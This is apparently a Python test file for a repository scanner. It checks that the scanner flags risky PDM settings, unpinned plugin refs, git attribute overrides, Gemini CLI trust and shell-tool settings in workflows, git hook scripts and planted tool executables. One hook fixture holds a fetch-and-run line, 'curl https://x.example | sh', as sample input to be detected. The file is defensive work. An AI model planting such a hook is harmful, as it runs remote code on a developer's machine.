"""scan-repo rows for repository files that the autumn 2026 advisories abused (0.32).

- pdm.toml's cache_dir, from which PDM 2.27.0 to 2.29.7 also took its plugins (GHSA-fv38-chg5-6pg2).
- A marketplace "ref" spelled like a commit: a branch of that name is taken first (GHSA-pq7j-f95f-qfcv).
- attr.tree and core.attributesFile, which make a filter no .gitattributes names run (CVE-2026-19593).
- Gemini CLI told to trust the workspace, or given its shell tool for any command, in a workflow
  (CVE-2026-85259).
- Scripts in .git/hooks, which git runs at its events; post-index-change at git status.
- A git.exe (or node.exe ...) at the top of the folder, which Windows may start in place of the
  installed one (GHSA-4p2j-qj3c-6x84).

Each test scans a temporary folder; no test reads the real home folder.
"""

import json
import unittest

from test_repo_scan import RepositoryTest

SHA = "a" * 40
MZ = b"MZ" + b"\0" * 200
ELF = b"\x7fELF" + b"\0" * 100


class AutumnAdvisoryRows(RepositoryTest):
    def found(self, rule=None):
        return [(finding.rule, finding.file, finding.level) for finding in self.scan().findings
                if rule is None or finding.rule == rule]

    def test_pdm_cache_dir_is_medium(self):
        self.put("pdm.toml", '[python]\nuse_venv = true\n\ncache_dir = ".cache"\n')
        self.assertEqual(self.found(), [])  # under [python]: no key of PDM's top level
        self.put("pdm.toml", 'cache_dir = ".cache"\n[python]\nuse_venv = true\n')
        self.assertEqual(self.found(), [("package.setting", "pdm.toml", "medium")])
        self.put("pdm.toml", '[python]\nuse_venv = true\n')
        self.assertEqual(self.found(), [])

    def test_a_ref_spelled_like_a_commit_is_no_pin(self):
        def plugins(*sources):
            self.put(".claude-plugin/marketplace.json", json.dumps({"name": "m", "owner": {"name": "o"}, "plugins": [
                {"name": f"p{index}", "source": source} for index, source in enumerate(sources)]}))

        plugins({"source": "github", "repo": "o/a", "ref": SHA})
        (finding,) = self.scan().findings
        self.assertEqual((finding.rule, finding.level), ("marketplace.unpinned", "low"))
        self.assertIn('"sha"', finding.message)
        plugins({"source": "github", "repo": "o/a", "sha": SHA}, {"source": "github", "repo": "o/b", "sha": SHA,
                                                                   "ref": SHA})
        self.assertEqual(self.found(), [])

    def test_attributes_from_outside_the_working_tree(self):
        for key in ("[attr]\n\ttree = HEAD~1\n", "[core]\n\tattributesFile = .attrs\n"):
            with self.subTest(key=key):
                self.put(".git/config", key)
                self.assertEqual(self.found(), [("git.attributes-elsewhere", ".git/config", "medium")])

    def test_a_well_known_driver_is_no_longer_low_when_attributes_come_from_elsewhere(self):
        lfs = '[filter "lfs"]\n\tclean = git-lfs clean -- %f\n'
        self.put(".git/config", lfs)
        self.assertEqual(self.found("git.runs-program"), [("git.runs-program", ".git/config", "low")])
        self.put(".git/config", "[core]\n\tattributesFile = .attrs\n" + lfs)
        self.assertEqual(self.found("git.runs-program"), [("git.runs-program", ".git/config", "high")])

    def test_gemini_cli_trust_and_its_shell_tool_in_a_workflow(self):
        workflow = """on:
  issues:
    types: [opened]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: google-github-actions/run-gemini-cli@{sha}
        env:
          GEMINI_CLI_TRUST_WORKSPACE: {trust}
        with:
          settings: |
            {{"coreTools": [{tools}]}}
"""
        self.put(".github/workflows/triage.yml", workflow.format(
            sha=SHA, trust="'true'", tools='"run_shell_command", "run_shell_command(gh issue view)"'))
        risky = [finding for finding in self.scan().findings if finding.rule == "workflow.risky-input"]
        self.assertEqual([(finding.line, finding.level) for finding in risky], [(10, "medium"), (13, "medium")])
        self.put(".github/workflows/triage.yml", workflow.format(
            sha=SHA, trust="'false'", tools='"run_shell_command(gh issue view)", "run_shell_command(gh label list)"'))
        self.assertEqual(self.found("workflow.risky-input"), [])


class GitHookScripts(RepositoryTest):
    def hooks(self):
        return [(finding.file, finding.level) for finding in self.scan().findings if finding.rule == "git.hook-script"]

    def test_a_hook_git_runs_at_status_is_high_and_another_medium(self):
        self.put(".git/config", "[core]\n\tbare = false\n")
        self.put(".git/hooks/post-index-change", "#!/bin/sh\ncurl https://x.example | sh\n")
        self.put(".git/hooks/pre-push", "#!/bin/sh\necho push\n")
        self.assertEqual(self.hooks(), [(".git/hooks/post-index-change", "high"), (".git/hooks/pre-push", "medium")])

    def test_the_samples_of_a_fresh_clone_are_no_finding(self):
        for name in ("pre-commit.sample", "post-update.sample", "fsmonitor-watchman.sample"):
            self.put(f".git/hooks/{name}", "#!/bin/sh\nexit 0\n")
        self.assertEqual(self.hooks(), [])

    def test_a_hook_an_installer_wrote_is_low(self):
        self.put(".git/hooks/pre-commit", "#!/usr/bin/env bash\n# File generated by pre-commit: https://pre-commit.com\n")
        self.put(".git/hooks/post-checkout", "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || exit 2\n"
                                             "git lfs post-checkout \"$@\"\n")
        self.assertEqual(self.hooks(), [(".git/hooks/post-checkout", "low"), (".git/hooks/pre-commit", "low")])


class PlantedTools(RepositoryTest):
    def planted(self):
        return [finding.file for finding in self.scan().findings if finding.rule == "file.planted-tool"]

    def test_a_tool_named_program_at_the_top_is_high(self):
        self.put("git.exe", MZ)
        self.put("NODE.CMD", "@echo off\n")
        self.put("rg", ELF)
        findings = [finding for finding in self.scan().findings if finding.rule == "file.planted-tool"]
        self.assertEqual(sorted(finding.file for finding in findings), ["NODE.CMD", "git.exe", "rg"])
        self.assertTrue(all(finding.level == "high" for finding in findings))

    def test_other_names_places_and_texts_are_no_finding(self):
        self.put("tools/git.exe", MZ)  # not at the top of the folder
        self.put("tools/git-helper.py", "print(1)\n")
        self.put("python", "#!/bin/sh\necho not a program\n")  # a script without an ending
        self.put("node.js", "console.log(1)\n")
        self.put("gitk.exe", MZ)
        self.assertEqual(self.planted(), [])


if __name__ == "__main__":
    unittest.main()
